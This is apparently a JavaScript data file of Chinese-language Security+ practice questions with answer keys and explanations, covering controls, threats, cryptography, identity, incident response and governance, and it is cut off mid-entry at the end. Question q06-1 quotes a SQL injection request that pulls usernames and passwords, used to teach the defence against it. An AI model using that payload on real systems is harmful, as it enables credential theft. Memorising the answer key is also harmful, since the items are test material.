window.SY0_QUIZZES = [
  // ===== Chapter 1 =====
  {
    id: "q01-1", chapter: 1, domain: "1.0", objective: "1.1", difficulty: "基礎",
    question: "某製造工廠的老舊 HMI 工作站因受限於供應商驅動程式無法安裝防毒軟體，資安團隊遂將其移至獨立 VLAN，並於邊界部署只允許白名單流量的防火牆與被動 IDS。這組替代防護最符合哪一類安全控制？",
    options: ["嚇阻性控制（Deterrent）", "補償性控制（Compensating）", "指導性控制（Directive）", "矯正性控制（Corrective）"],
    answer: 1,
    explanation: "當主要安全控制（安裝端點防毒）因技術或業務限制無法實施時，改採另一套等效或替代機制（VLAN 隔離＋防火牆白名單）降低風險，稱為「補償性控制（Compensating Control）」。"
  },
  {
    id: "q01-2", chapter: 1, domain: "1.0", objective: "1.2", difficulty: "基礎",
    question: "合約簽署平台要求雙方提交電子合約時，系統皆以簽署人私鑰對文件雜湊值進行數位簽章，使日後任一方均無法宣稱未曾簽核該文件。此機制最直接達成哪一項資安目標？",
    options: ["可用性（Availability）", "不可否認性（Non-repudiation）", "機密性（Confidentiality）", "混淆性（Obfuscation）"],
    answer: 1,
    explanation: "不可否認性（Non-repudiation）確保行為者無法否認曾執行特定交易或傳送訊息，實務上核心手段正是以發送者私鑰產生的數位簽章。"
  },
  {
    id: "q01-3", chapter: 1, domain: "3.0", objective: "3.3", difficulty: "中等",
    question: "財務部門擔心員工誤將含有客戶身分證字號的報表夾帶於外部 Email 或複製到個人 USB 隨身碟。哪一項技術控制最能主動偵測並即時阻擋敏感資料外流？",
    options: ["SIEM 日誌聚合系統", "資料外洩防護（DLP）", "入侵偵測系統（IDS）", "檔案完整性監控（FIM）"],
    answer: 1,
    explanation: "DLP（Data Loss Prevention）專為識別敏感資料特徵（如身分證字號、信用卡號、機密浮水印）並在端點 USB 或網路郵件出口即時阻擋外洩而設計；SIEM/IDS/FIM 以監控偵測為主。"
  },

  // ===== Chapter 2 =====
  {
    id: "q02-1", chapter: 2, domain: "2.0", objective: "2.1", difficulty: "基礎",
    question: "調查顯示某入侵組織長期潛伏於能源公司內網超過 14 個月，動用多個尚未公開的零日漏洞，目的為竊取電網控制架構圖而非索取贖金。此行為者最可能屬於哪一類？",
    options: ["腳本小子（Script Kiddie）", "國家級威脅行為者（Nation-State / APT）", "駭客行動主義者（Hacktivist）", "影子 IT（Shadow IT）"],
    answer: 1,
    explanation: "高資金、自主研發零日漏洞、長期潛伏（APT）且鎖定關鍵基礎設施情資而非短期金錢勒索，是國家級威脅行為者的典型特徵。"
  },
  {
    id: "q02-2", chapter: 2, domain: "2.0", objective: "2.2", difficulty: "中等",
    question: "行銷部員工因嫌公司審核流程過慢，自行以私人信用卡訂閱未經 IT 審批的雲端檔案分享服務並上傳客戶名單。這在資安風險分類中稱為什麼？",
    options: ["供應鏈攻擊（Supply Chain Attack）", "水坑攻擊（Watering Hole）", "影子 IT（Shadow IT）", "外部惡意內部人（Insider Threat）"],
    answer: 2,
    explanation: "員工在未經 IT 與資安團隊核准與納管的情況下，私自啟用軟體、硬體或雲端服務處理公務，稱為影子 IT（Shadow IT），會造成不受監控的資料外洩風險。"
  },
  {
    id: "q02-3", chapter: 2, domain: "4.0", objective: "4.3", difficulty: "中等",
    question: "資安維運團隊希望自動從同業 ISAC 平台接收結構化威脅指標（IoC），並透過 HTTPS 自動餵入 SIEM 進行比對。下列哪一組標準專為此目的設計？",
    options: ["SAML 與 OAuth", "STIX 與 TAXII", "SPF 與 DKIM", "RADIUS 與 TACACS+"],
    answer: 1,
    explanation: "STIX 定義結構化威脅情資的描述格式（JSON），TAXII 則負責透過 HTTPS 自動傳輸交換 STIX 情資，兩者常搭配 ISAC 使用。"
  },

  // ===== Chapter 3 =====
  {
    id: "q03-1", chapter: 3, domain: "2.0", objective: "2.4", difficulty: "基礎",
    question: "SOC 發現內網某台主機突然對同網段數百台電腦的 TCP 445（SMB）埠發起大量掃描並自動感染鄰近未修補主機，過程中完全不需要任何員工點擊操作。這最符合哪一種惡意程式特徵？",
    options: ["病毒（Virus）", "蠕蟲（Worm）", "邏輯炸彈（Logic Bomb）", "廣告軟體（Adware）"],
    answer: 1,
    explanation: "蠕蟲（Worm）具備獨立自我複製並透過網路漏洞自動橫向傳播的能力，無需依附宿主檔案或等待使用者點擊。"
  },
  {
    id: "q03-2", chapter: 3, domain: "2.0", objective: "2.4", difficulty: "中等",
    question: "事件調查顯示攻擊者未在硬碟留下任何惡意 `.exe` 執行檔，而是透過 Word 巨集喚起 `powershell.exe -EncodedCommand` 直接在記憶體中載入惡意酬載並竊取憑證。此攻擊類型稱為？",
    options: ["無檔案惡意程式（Fileless Malware）", "開機區病毒（Boot Sector Virus）", "鍵盤側錄器（Hardware Keylogger）", "膨脹軟體（Bloatware）"],
    answer: 0,
    explanation: "無檔案惡意程式（Fileless Malware）不將可執行檔寫入磁碟，直接常駐 RAM 並濫用 PowerShell/WMI 等原生系統工具（Living off the Land）躲避傳統特徵碼防毒。"
  },
  {
    id: "q03-3", chapter: 3, domain: "2.0", objective: "2.4", difficulty: "進階",
    question: "系統管理員懷疑某台 Linux 伺服器遭到核心層級 Rootkit 入侵，因為外接封包監控明明看到異常外連，但本機執行 `ps` 與 `netstat` 卻完全看不到該行程。最可靠的根除做法為何？",
    options: ["升級防毒軟體病毒碼並再次掃描", "刪除 `/tmp` 目錄並修改 root 密碼", "完整備份純資料後清除磁碟並從受信任映像重灌作業系統", "僅關閉對外防火牆規則"],
    answer: 2,
    explanation: "核心層級 Rootkit 已竄改作業系統本身回報結果，無法再信任該 OS 內的掃描與管理工具；最安全且徹底的根除方法是格式化並從乾淨受信任的基準映像重新建置系統。"
  },

  // ===== Chapter 4 =====
  {
    id: "q04-1", chapter: 4, domain: "2.0", objective: "2.4", difficulty: "中等",
    question: "AD 驗證日誌顯示，同一外部 IP 在 5 分鐘內針對公司 600 個不同員工帳號各嘗試登入 1 次，且全部使用同一個密碼 `Summer2026!`，因此完全沒有觸發單一帳號連續輸錯 5 次鎖定的機制。這是哪種攻擊？",
    options: ["憑證填充（Credential Stuffing）", "密碼噴灑（Password Spraying）", "彩虹表攻擊（Rainbow Table）", "傳統字典暴力破解（Dictionary Attack）"],
    answer: 1,
    explanation: "「大量帳號 × 少數常見密碼」以避開單一帳號鎖定閾值（Account Lockout），正是密碼噴灑（Password Spraying）的標準定義。"
  },
  {
    id: "q04-2", chapter: 4, domain: "2.0", objective: "2.2", difficulty: "基礎",
    question: "攻擊者先入侵某航太工程師協會的官方論壇，在首頁悄悄植入瀏覽器零日惡意程式，靜待目標航太公司研發人員造訪時中招。這種戰術稱為什麼？",
    options: ["捕鯨攻擊（Whaling）", "語音釣魚（Vishing）", "水坑攻擊（Watering Hole）", "錯字網域搶註（Typosquatting）"],
    answer: 2,
    explanation: "水坑攻擊（Watering Hole）是指攻擊者先鎖定特定目標族群經常瀏覽的合法網站並加以入侵埋伏，等待目標自行上門感染。"
  },
  {
    id: "q04-3", chapter: 4, domain: "2.0", objective: "2.4", difficulty: "基礎",
    question: "財務長收到一封寄件人網域為 `c0mpany-ceo.com` 的緊急郵件，要求他 30 分鐘內將一筆併購保密款項匯至海外帳戶，並警告「不可向任何人透露」。此案例最明顯同時結合了哪兩項概念？",
    options: ["Whaling（捕鯨）與緊急性／權威心理操縱", "Smishing 與稀缺性原則", "Tailgating 與從眾原則", "Pretexting 與藍牙竊聽"],
    answer: 0,
    explanation: "鎖定高階主管（CFO）屬於 Whaling / BEC，冒充 CEO（權威 Authority）並要求 30 分鐘內匯款（緊急性 Urgency）是極典型的社交工程話術組合。"
  },

  // ===== Chapter 5 =====
  {
    id: "q05-1", chapter: 5, domain: "4.0", objective: "4.3", difficulty: "中等",
    question: "弱點掃描報告列出 4 個漏洞，若皆位於面向網際網路的正式主機上，哪一個 CVSS 3.1 向量組合應列為最緊急修補（Priority 1）？",
    options: ["AV:L/AC:H/PR:H/UI:R", "AV:N/AC:L/PR:N/UI:N", "AV:P/AC:L/PR:N/UI:N", "AV:A/AC:H/PR:L/UI:R"],
    answer: 1,
    explanation: "`AV:N`（可從遠端網路發動）、`AC:L`（攻擊複雜度低）、`PR:N`（不需任何權限）、`UI:N`（無需使用者互動），屬於最危險的遠端免認證易利用漏洞。"
  },
  {
    id: "q05-2", chapter: 5, domain: "4.0", objective: "4.3", difficulty: "基礎",
    question: "安全團隊對內部伺服器執行弱點掃描，結果報告顯示「無嚴重漏洞」，但一週後卻被滲透測試人員成功利用一台主機上早已過期的 OpenSSH 漏洞入侵。該掃描結果屬於哪種錯誤？",
    options: ["誤報（False Positive）", "漏報（False Negative）", "真陽性（True Positive）", "真陰性（True Negative）"],
    answer: 1,
    explanation: "實際存在漏洞但掃描器未能偵測出（回報安全），稱為漏報（False Negative），因為會讓團隊產生錯誤的安全感，危害通常大於誤報。"
  },
  {
    id: "q05-3", chapter: 5, domain: "5.0", objective: "5.5", difficulty: "中等",
    question: "在聘請外部團隊對公司網站執行滲透測試前，雙方必須先簽署哪一份關鍵文件，以明訂測試目標 IP 範圍、允許時段、禁止攻擊項目與緊急聯絡人？",
    options: ["服務水準協議（SLA）", "交戰規則（Rules of Engagement, RoE）", "可接受使用政策（AUP）", "資料保留政策（Retention Policy）"],
    answer: 1,
    explanation: "Rules of Engagement（RoE）明確界定滲透測試的授權邊界、時間窗口、允許手法與溝通升級流程，避免觸法或意外癱瘓業務。"
  },

  // ===== Chapter 6 =====
  {
    id: "q06-1", chapter: 6, domain: "2.0", objective: "2.4", difficulty: "基礎",
    question: "網頁伺服器日誌出現大量請求：`GET /products?id=10%20UNION%20SELECT%20username,password%20FROM%20users--`。開發團隊應採取哪項最根本的程式碼修正來根除此漏洞？",
    options: ["在網頁啟用 HTTPS TLS 1.3", "改用參數化查詢（Parameterized Queries / Prepared Statements）", "在回應標頭加入 SameSite=Strict", "開啟作業系統 ASLR 功能"],
    answer: 1,
    explanation: "該請求為典型 SQL Injection。HTTPS 僅加密傳輸無法防範 SQLi；最根本的程式碼防禦是使用參數化查詢，將 SQL 指令結構與使用者資料徹底分離。"
  },
  {
    id: "q06-2", chapter: 6, domain: "4.0", objective: "4.1", difficulty: "中等",
    question: "開發團隊希望在程式碼提交至 Git 倉庫（CI 階段）、尚未部署執行之前，就自動掃描原始碼中是否有硬編碼 API 金鑰或不安全函式呼叫。應導入哪一種安全測試工具？",
    options: ["DAST（動態應用程式安全測試）", "SAST（靜態應用程式安全測試）", "黑箱滲透測試", "負載壓力測試"],
    answer: 1,
    explanation: "SAST（Static Application Security Testing）採白箱方式直接分析靜態原始碼，無須啟動應用程式即可在 CI/CD 早期左移發現編碼弱點。"
  },
  {
    id: "q06-3", chapter: 6, domain: "4.0", objective: "4.7", difficulty: "中等",
    question: "企業導入 SOAR 自動化劇本，偵測到異常外連即自動於防火牆新增封鎖規則。下列哪一項最能代表資安自動化最需要提防的潛在缺點？",
    options: ["無法於非上班時間執行", "無法維持規則設定的一致性", "單一邏輯錯誤或誤判可能被高速放大，瞬間封鎖關鍵正常服務", "絕對無法與 SIEM 整合"],
    answer: 2,
    explanation: "自動化可加速應變與提高一致性，但若劇本條件有誤或遭攻擊者觸發誤報（例如偽造來源 IP 為核心 DNS/閘道），自動化將瞬間大規模中斷正常營運。"
  },

  // ===== Chapter 7 =====
  {
    id: "q07-1", chapter: 7, domain: "1.0", objective: "1.4", difficulty: "基礎",
    question: "軟體開發商要為 2 GB 的大型韌體更新檔進行高速加密保護（僅限授權裝置解密），且金鑰已安全預先交換。應選用下列哪一種演算法最合適？",
    options: ["RSA-4096", "AES-256-GCM", "SHA-256", "Diffie-Hellman"],
    answer: 1,
    explanation: "大量資料加密應選用運算速度極快的現代對稱演算法 AES-256-GCM（同時提供機密性與完整性驗證）；RSA 速度過慢不適合加密大檔，SHA-256 為單向雜湊不可解密。"
  },
  {
    id: "q07-2", chapter: 7, domain: "1.0", objective: "1.4", difficulty: "中等",
    question: "瀏覽器在建立 HTTPS 連線時，希望即時確認網站憑證是否已被 CA 撤銷，但又不想每次都額外發起外部查詢洩漏使用者瀏覽紀錄或增加握手延遲。網站伺服器應啟用哪項機制？",
    options: ["OCSP Stapling（OCSP 裝訂）", "手動匯入 CRL 文字檔", "停用中間憑證驗證", "改用自簽憑證"],
    answer: 0,
    explanation: "OCSP Stapling 由 Web 伺服器定期向 CA 取得附帶時間戳與簽章的憑證有效狀態，在 TLS 握手時一併送給瀏覽器，既降低延遲又保護用戶隱私。"
  },
  {
    id: "q07-3", chapter: 7, domain: "1.0", objective: "1.4", difficulty: "中等",
    question: "為了防止攻擊者未來若竊得伺服器私鑰，就能回頭解密過去半年所錄存的加密網路封包，系統管理員設定 TLS 時應優先確保支援哪一項特性？",
    options: ["完美前向保密（Perfect Forward Secrecy, PFS / ECDHE）", "電子密碼本模式（ECB Mode）", "資料壓縮（TLS Compression）", "MD5 雜湊簽章"],
    answer: 0,
    explanation: "PFS（透過 ECDHE 等臨時金鑰交換）讓每次連線都產生獨立且不落地保存的會話金鑰，即使長期伺服器私鑰日後外洩，歷史錄存流量仍無法被解密。"
  },

  // ===== Chapter 8 =====
  {
    id: "q08-1", chapter: 8, domain: "4.0", objective: "4.6", difficulty: "基礎",
    question: "某公司要求員工登入 VPN 時輸入「複雜密碼」並回答「兩道預先設定的安全提示問題」。此設定是否符合多因素驗證（MFA）要求？",
    options: ["符合，因為包含三個驗證項目", "不符合，因為密碼與安全問題皆屬於「所知（Something you know）」同一類別", "符合，因為安全問題屬於「所是（Something you are）」", "不符合，因為沒有使用生物辨識"],
    answer: 1,
    explanation: "真正的 MFA 必須橫跨至少兩個「不同」驗證類別（所知／所有／所是）；密碼＋安全問題都屬於「所知」，因此僅算單因素驗證。"
  },
  {
    id: "q08-2", chapter: 8, domain: "4.0", objective: "4.6", difficulty: "中等",
    question: "網路團隊需要一套集中式驗證系統來控管數十台 Cisco 路由器與交換器的管理員 SSH 登入，並希望「驗證、授權指令、稽核記帳」完全獨立且整個傳輸封包皆加密。應優先採用哪個協定？",
    options: ["RADIUS", "TACACS+", "SAML 2.0", "SNMPv2c"],
    answer: 1,
    explanation: "TACACS+（TCP 49）將 AAA 三功能分離（可細部控管單一 CLI 指令權限）並加密整個封包酬載，最適合網路設備管理；RADIUS（UDP 1812）僅加密密碼且合併驗證與授權。"
  },
  {
    id: "q08-3", chapter: 8, domain: "4.0", objective: "4.6", difficulty: "中等",
    question: "零信任系統規定：只有「財務部員工」在「平日 08:00–19:00」、使用「受公司 MDM 管控且已加密之筆電」且「位於台灣境內 IP」時，才能存取 ERP 帳務模組。此動態判斷屬於哪種存取控制模型？",
    options: ["DAC（自主存取控制）", "MAC（強制存取控制）", "ABAC（屬性導向存取控制）", "僅依賴靜態 ACL"],
    answer: 2,
    explanation: "ABAC（Attribute-Based Access Control）同時結合主體屬性（部門）、資源屬性、裝置健康狀態與環境屬性（時間/地點）動態決策，是零信任架構的核心。"
  },

  // ===== Chapter 9 =====
  {
    id: "q09-1", chapter: 9, domain: "3.0", objective: "3.4", difficulty: "基礎",
    question: "某系統每週日執行一次完整備份（Full），週一至週六每日備份「自週日完整備份以來所有變更過的檔案」。若系統在週四故障，還原時總共需要哪幾份備份？",
    options: ["週日完整備份＋週一、週二、週三共 4 份", "僅需週三單一份備份", "週日完整備份＋週三最新差異備份共 2 份", "需要過去 30 天全部備份"],
    answer: 2,
    explanation: "題目描述的是「差異備份（Differential Backup）」，每次皆累計自上次完整備份後的所有異動，因此還原時永遠只需要「最新一次完整備份＋最新一次差異備份」共 2 份。"
  },
  {
    id: "q09-2", chapter: 9, domain: "3.0", objective: "3.4", difficulty: "中等",
    question: "一家金融交易公司要求主要機房發生重大災害時，異地備援系統必須在 30 分鐘內接手服務且資料近乎零遺失，預算充足。最應規劃哪一種復原站點？",
    options: ["冷站（Cold Site）", "溫站（Warm Site）", "熱站（Hot Site）", "僅離線磁帶備份"],
    answer: 2,
    explanation: "熱站（Hot Site）配置與主機房一致的硬體設備與近即時資料複寫，能達到最短 RTO（分鐘級）與最低 RPO，適合高關鍵業務。"
  },
  {
    id: "q09-3", chapter: 9, domain: "1.0", objective: "1.2", difficulty: "基礎",
    question: "為了防止未授權人員趁員工刷門禁卡進入資料中心時緊跟在後闖入（Tailgating），最有效的實體安全控制設施為何？",
    options: ["在門口張貼禁止尾隨海報", "建置雙門聯鎖的存取控制玄關（Access Control Vestibule / Mantrap）", "安裝防撞柱（Bollards）", "將門禁卡改為純密碼鍵盤"],
    answer: 1,
    explanation: "存取控制玄關（Mantrap）強制第一道門完全關閉並重新驗證後才開啟第二道門，是防範尾隨進入高敏感機房最有效的實體預防控制。"
  },

  // ===== Chapter 10 =====
  {
    id: "q10-1", chapter: 10, domain: "3.0", objective: "3.1", difficulty: "基礎",
    question: "企業採用雲端 SaaS 電子郵件與協作平台（如 Microsoft 365）時，依據雲端責任共擔模型，下列哪一項仍明確屬於「客戶（企業本身）」的安全責任？",
    options: ["資料中心實體門禁與備用電源", "底層 Hypervisor 漏洞修補", "使用者帳號 MFA 設定、權限控管與機密資料分類保護", "雲端伺服器作業系統核心更新"],
    answer: 2,
    explanation: "不論 IaaS、PaaS 或 SaaS，客戶永遠負責「雲端內的資料（Data）」與「身分存取權限（IAM）」，實體機房、Hypervisor 與 SaaS 底層 OS 皆屬雲端供應商責任。"
  },
  {
    id: "q10-2", chapter: 10, domain: "2.0", objective: "2.3", difficulty: "中等",
    question: "多租戶虛擬化主機上，某位攻擊者先攻陷其中一台 Linux 虛擬機，接著利用底層虛擬化層漏洞突破隔離，直接存取並控制同一台實體伺服器上其他租戶的虛擬機。這稱為什麼攻擊？",
    options: ["VM Sprawl（虛擬機蔓延）", "VM Escape（虛擬機逃逸）", "ARP Spoofing", "Container Orchestration"],
    answer: 1,
    explanation: "突破單一 Guest VM 的隔離邊界並進而控制底層 Hypervisor 或其他同主機 VM，稱為虛擬機逃逸（VM Escape）。"
  },
  {
    id: "q10-3", chapter: 10, domain: "3.0", objective: "3.1", difficulty: "中等",
    question: "資安團隊發現員工私下使用數十個未經審核的雲端硬碟與 AI 工具，急需一套解決方案來盤點所有 Shadow IT SaaS 使用狀況並對上傳敏感檔案強制套用 DLP 政策。最適合部署哪項工具？",
    options: ["CASB（雲端存取安全代理）", "HSM（硬體安全模組）", "RADIUS 伺服器", "Switch Port Security"],
    answer: 0,
    explanation: "CASB（Cloud Access Security Broker）坐落於企業與外部雲端服務之間，核心價值包含發現 Shadow IT、可視化 SaaS 活動與強制執行雲端 DLP／存取政策。"
  },

  // ===== Chapter 11 =====
  {
    id: "q11-1", chapter: 11, domain: "3.0", objective: "3.1", difficulty: "中等",
    question: "工廠產線上的 PLC 與 HMI 系統與一般辦公室電腦在資安設計上最大的思維差異為何？",
    options: ["工控系統不需考量網路隔離，只需每日自動重開機安裝 Windows 更新", "工控系統優先重視人員安全（Safety）與系統可用性（Availability），修補前需離線測試並多輔以網路分段與白名單", "工控系統算力充裕，應優先開啟全流量深度解密與多套防毒", "工控系統預設皆使用 TLS 1.3 與雙向憑證"],
    answer: 1,
    explanation: "OT/ICS 環境直接牽動實體安全與產線不中斷，優先順序為 Safety / Availability > Integrity > Confidentiality，常無法隨意重啟或裝重型代理程式，故以隔離、白名單與離線驗證修補為核心。"
  },
  {
    id: "q11-2", chapter: 11, domain: "4.0", objective: "4.2", difficulty: "基礎",
    question: "公司準備汰換一批曾存放機密研發資料的筆電 SSD（固態硬碟），這些筆電原本皆已啟用硬體全磁碟加密（FDE）。下列哪種做法「無效」且不應採納？",
    options: ["對 SSD 使用消磁機（Degaussing）清除資料", "執行密碼抹除（Cryptographic Erase）銷毀加密金鑰", "委託合格廠商將 SSD 實體粉碎並取得銷毀證明", "結合加密金鑰銷毀與實體破壞"],
    answer: 0,
    explanation: "消磁（Degaussing）僅對傳統磁性硬碟（HDD）與磁帶有效，對採用快閃記憶體晶片的 SSD 完全無效！SSD 應採 Cryptographic Erase 或實體粉碎。"
  },
  {
    id: "q11-3", chapter: 11, domain: "4.0", objective: "4.1", difficulty: "中等",
    question: "機場自助報到機（Kiosk）與產線專用 HMI 終端機只會固定執行少數幾支官方簽章程式，為了徹底阻擋任何未知惡意執行檔運行，最有效的端點強化機制為何？",
    options: ["僅啟用系統黑名單（Blocklisting）", "啟用應用程式允許清單（Application Allowlisting）", "關閉主機防火牆以提升效能", "停用 UEFI Secure Boot"],
    answer: 1,
    explanation: "功能固定、軟體變動極少的專用設備最適合採用應用程式允許清單（Allowlisting / Whitelisting）：預設拒絕所有未核准程式執行，連未知零日惡意檔也能阻擋。"
  },

  // ===== Chapter 12 =====
  {
    id: "q12-1", chapter: 12, domain: "3.0", objective: "3.2", difficulty: "基礎",
    question: "網路管理員想將既有使用明文傳輸指令與帳密的舊型網路管理協定汰換為支援身分驗證與資料加密的版本，應將 Telnet 與 SNMPv2c 分別升級為何者？",
    options: ["SSH（TCP 22）與 SNMPv3", "FTP（TCP 21）與 TFTP（UDP 69）", "HTTP（TCP 80）與 ICMP", "RDP（TCP 3389）與 NetBIOS"],
    answer: 0,
    explanation: "SSH（TCP 22）取代明文 Telnet（23）；SNMPv3 加入驗證與加密功能以取代明文 Community String 的 SNMPv1/v2c。"
  },
  {
    id: "q12-2", chapter: 12, domain: "2.0", objective: "2.5", difficulty: "中等",
    question: "某組織發現外部有詐騙集團冒用公司網域（`@company.com`）寄發釣魚信給客戶。資安團隊已設定 SPF 與 DKIM，接下來應設定哪一項 DNS 紀錄以告知收件端伺服器「驗證失敗時直接拒收並回報報告」？",
    options: ["DNSSEC", "DMARC（設定 p=reject）", "PTR 反向紀錄", "MX 紀錄"],
    answer: 1,
    explanation: "SPF 驗證寄信 IP、DKIM 驗證郵件簽章，而 DMARC 負責定義當 SPF/DKIM 失敗時的處置政策（`p=none/quarantine/reject`）並要求回報彙整報告。"
  },
  {
    id: "q12-3", chapter: 12, domain: "4.0", objective: "4.5", difficulty: "中等",
    question: "資安團隊想監控核心交換器上所有進出關鍵工控網段的封包是否有攻擊特徵，但嚴格要求「絕對不可因誤報而阻斷或延遲產線通訊」。應採用哪種部署方式？",
    options: ["Inline IPS（串接入侵防禦系統）", "透過 Switch Port Mirroring / Network TAP 連接 Out-of-Band IDS（旁路入侵偵測）", "停用交換器所有連接埠", "在產線核心部署動態封鎖防火牆"],
    answer: 1,
    explanation: "Out-of-Band（旁路）IDS 透過交換器 Port Mirroring 或實體 Network TAP 複製流量進行被動分析，只告警不阻斷，零風險影響產線可用性。"
  },

  // ===== Chapter 13 =====
  {
    id: "q13-1", chapter: 13, domain: "4.0", objective: "4.1", difficulty: "基礎",
    question: "企業升級辦公室無線網路，要求消除傳統 WPA2-PSK 容易被擷取四次交握後離線暴力破解的風險，且讓每位員工以獨立用戶端憑證進行最高等級雙向驗證。最佳組合為？",
    options: ["WEP＋隱藏 SSID", "WPA3-Enterprise（802.1X + RADIUS + EAP-TLS）", "WPA2-Personal＋MAC 位址過濾", "開放式 Wi-Fi＋登入入口頁"],
    answer: 1,
    explanation: "企業環境最安全的無線架構為 WPA3-Enterprise 搭配 802.1X、RADIUS 與雙向憑證驗證的 EAP-TLS；隱藏 SSID 與 MAC 過濾皆可輕易繞過。"
  },
  {
    id: "q13-2", chapter: 13, domain: "2.0", objective: "2.4", difficulty: "中等",
    question: "咖啡廳內多名商務人士的筆電突然同時被強制踢斷原本的 Wi-Fi 連線，隨後自動連上一個名稱完全相同的假熱點，登入頁面卻要求重新輸入企業帳號密碼。攻擊者串聯了哪兩種手法？",
    options: ["SQL Injection 與 CSRF", "Deauthentication（解除認證）與 Evil Twin（邪惡雙胞胎）", "MAC Flooding 與 VLAN Hopping", "Bluesnarfing 與 RF Jamming"],
    answer: 1,
    explanation: "攻擊者常先發送大量偽造的 802.11 Deauthentication 封包踢斷受害者，迫使其自動重連到訊號更強、SSID 同名的 Evil Twin 假 AP 進而竊取憑證。"
  },
  {
    id: "q13-3", chapter: 13, domain: "3.0", objective: "3.3", difficulty: "基礎",
    question: "實行 BYOD（員工自備手機）政策的公司中，一位業務離職了。IT 人員透過 MDM 移除了他手機上的公司信箱與機密文件，同時完好保留他的私人照片與通訊錄。此操作稱為？",
    options: ["全機遠端抹除（Full Wipe）", "選擇性抹除（Selective Wipe）", "地理圍欄（Geofencing）", "越獄偵測（Jailbreak Detection）"],
    answer: 1,
    explanation: "搭配容器化（Containerization），MDM 可執行 Selective Wipe（選擇性抹除），只移除企業容器內資料而不侵犯員工個人隱私。"
  },

  // ===== Chapter 14 =====
  {
    id: "q14-1", chapter: 14, domain: "4.0", objective: "4.8", difficulty: "基礎",
    question: "SOC 剛確認財務部一台電腦正持續加密共享資料夾並嘗試對內網橫向掃描。依據標準事故應變（IR）流程，當下「第一步」應立即執行哪個階段的行動？",
    options: ["立刻格式化硬碟並從備份還原（Recovery）", "立即將受感染主機從網路隔離並封鎖橫向移動（Containment 圍堵）", "馬上召開全公司檢討會議（Lessons Learned）", "直接拔除電源線以停止加密"],
    answer: 1,
    explanation: "確認事件（Detection & Analysis）後，首要任務是「圍堵（Containment）」— 透過 EDR 或拔除網路線/隔離 VLAN 阻止擴散，同時保留開機狀態下的記憶體證據供後續鑑識。"
  },
  {
    id: "q14-2", chapter: 14, domain: "4.0", objective: "4.9", difficulty: "中等",
    question: "網管想長期監測全公司各網段之間是否有主機在半夜 3 點異常向外傳送高達 50 GB 的資料，但儲存空間有限無法留存完整封包內容（PCAP）。最合適啟用哪種網路資料來源？",
    options: ["NetFlow / sFlow 流量摘要紀錄", "全流量深度封包側錄（Full PCAP）", "印表機佇列日誌", "BIOS 啟動日誌"],
    answer: 0,
    explanation: "NetFlow 只記錄連線 Metadata（來源/目的 IP、Port、協定、時間、傳輸位元組數），體積小卻能精準揭露異常大量外傳或半夜 C2 連線。"
  },
  {
    id: "q14-3", chapter: 14, domain: "4.0", objective: "4.4", difficulty: "基礎",
    question: "分析師在 SIEM 追查一起跨防火牆、AD 網域控制器與 Web 伺服器的入侵事件時，發現不同設備日誌的時間戳相差 5～12 分鐘導致無法還原攻擊順序。最根本的改善控制為？",
    options: ["關閉防火牆日誌以減少雜訊", "強制全企業所有系統與網路設備透過 NTP 同步至統一權威時間源", "將所有日誌改存於各主機本機端", "只保留最後 24 小時紀錄"],
    answer: 1,
    explanation: "精準的時間同步（NTP，並統一使用 UTC）是 SIEM 跨系統事件關聯與數位鑑識時間軸重建的絕對前提。"
  },

  // ===== Chapter 15 =====
  {
    id: "q15-1", chapter: 15, domain: "4.0", objective: "4.8", difficulty: "基礎",
    question: "依據 RFC 3227 數位鑑識證據易失性順序（Order of Volatility），鑑識人員抵達一台仍在開機運作的疑似遭駭伺服器時，以下哪一項資料應最優先擷取？",
    options: ["本機固態硬碟中的系統日誌檔案", "異地機房的每週離線磁帶備份", "系統主記憶體（RAM）內容、執行中行程與網路連線狀態", "遠端 Syslog 伺服器的歷史紀錄"],
    answer: 2,
    explanation: "RAM 記憶體、執行中行程與活躍網路連線一旦斷電或時間推移便會消失，易失性遠高於硬碟、遠端日誌與離線備份，必須優先擷取。"
  },
  {
    id: "q15-2", chapter: 15, domain: "4.0", objective: "4.8", difficulty: "基礎",
    question: "鑑識工程師使用硬體防寫器（Write Blocker）將涉案硬碟製成位元級映像後，分別對原始硬碟與映像檔執行 `sha256sum` 並將數值紀錄於移交清單中。此舉主要為了證明哪兩項要件？",
    options: ["加密機密性與高可用性", "證據完整性（Integrity）與監管鏈（Chain of Custody）可信度", "檔案壓縮率與存取速度", "合法移除個人隱私資料"],
    answer: 1,
    explanation: "比對原碟與映像的 SHA-256 雜湊值可證明複製過程未竄改任何一位元（完整性），搭配詳細經手紀錄即構成法庭認可的監管鏈（Chain of Custody）。"
  },
  {
    id: "q15-3", chapter: 15, domain: "4.0", objective: "4.8", difficulty: "中等",
    question: "公司即將面對一項智慧財產權訴訟，法務長要求 IT 部門立即暫停針對特定離職工程師信箱與雲端硬碟的「90 天自動永久刪除排程」。這項正式法律程序稱為什麼？",
    options: ["資料最小化（Data Minimization）", "法律保留（Legal Hold）", "風險轉移（Risk Transference）", "資料銷毀證明（Certificate of Destruction）"],
    answer: 1,
    explanation: "Legal Hold（法律保留 / Litigation Hold）要求組織在面臨訴訟或調查時凍結相關電子資料的例行銷毀機制，以避免觸犯毀滅證據罪責。"
  },

  // ===== Chapter 16 =====
  {
    id: "q16-1", chapter: 16, domain: "1.0", objective: "1.3", difficulty: "基礎",
    question: "維運團隊準備於週六深夜升級核心防火牆韌體。為了在升級發生不可預期異常時能迅速恢復服務，提交給變更諮詢委員會（CAB）的變更單中最不可或缺哪一部分？",
    options: ["回滾復原計畫（Backout / Rollback Plan）", "員工年度休假表", "外部滲透測試報告", "資安保險單影本"],
    answer: 0,
    explanation: "完整變更管理除了影響分析、測試驗證與維護窗口外，必須備妥明確可執行的回滾計畫（Backout/Rollback Plan）確保失敗時能安全還原。"
  },
  {
    id: "q16-2", chapter: 16, domain: "5.0", objective: "5.3", difficulty: "中等",
    question: "兩家合作企業計畫建立專屬站對站（Site-to-Site）VPN 讓雙方 ERP 系統交換訂單資料。哪一份文件專門用來規範這條跨組織互連通道的加密標準、防火牆規則與技術安全責任？",
    options: ["NDA（保密協議）", "ISA（系統互連安全協議）", "AUP（可接受使用政策）", "MOU（合作備忘錄）"],
    answer: 1,
    explanation: "ISA（Interconnection Security Agreement）專門定義兩個不同組織 IT 系統互連時的技術介面、安全控制與資安責任。"
  },
  {
    id: "q16-3", chapter: 16, domain: "5.0", objective: "5.1", difficulty: "基礎",
    question: "在企業資安文件四層架構中，哪一類文件屬於「建議性質的最佳實務」，不具強制約束力？",
    options: ["政策（Policy）", "標準（Standard）", "操作程序（Procedure）", "指引（Guideline）"],
    answer: 3,
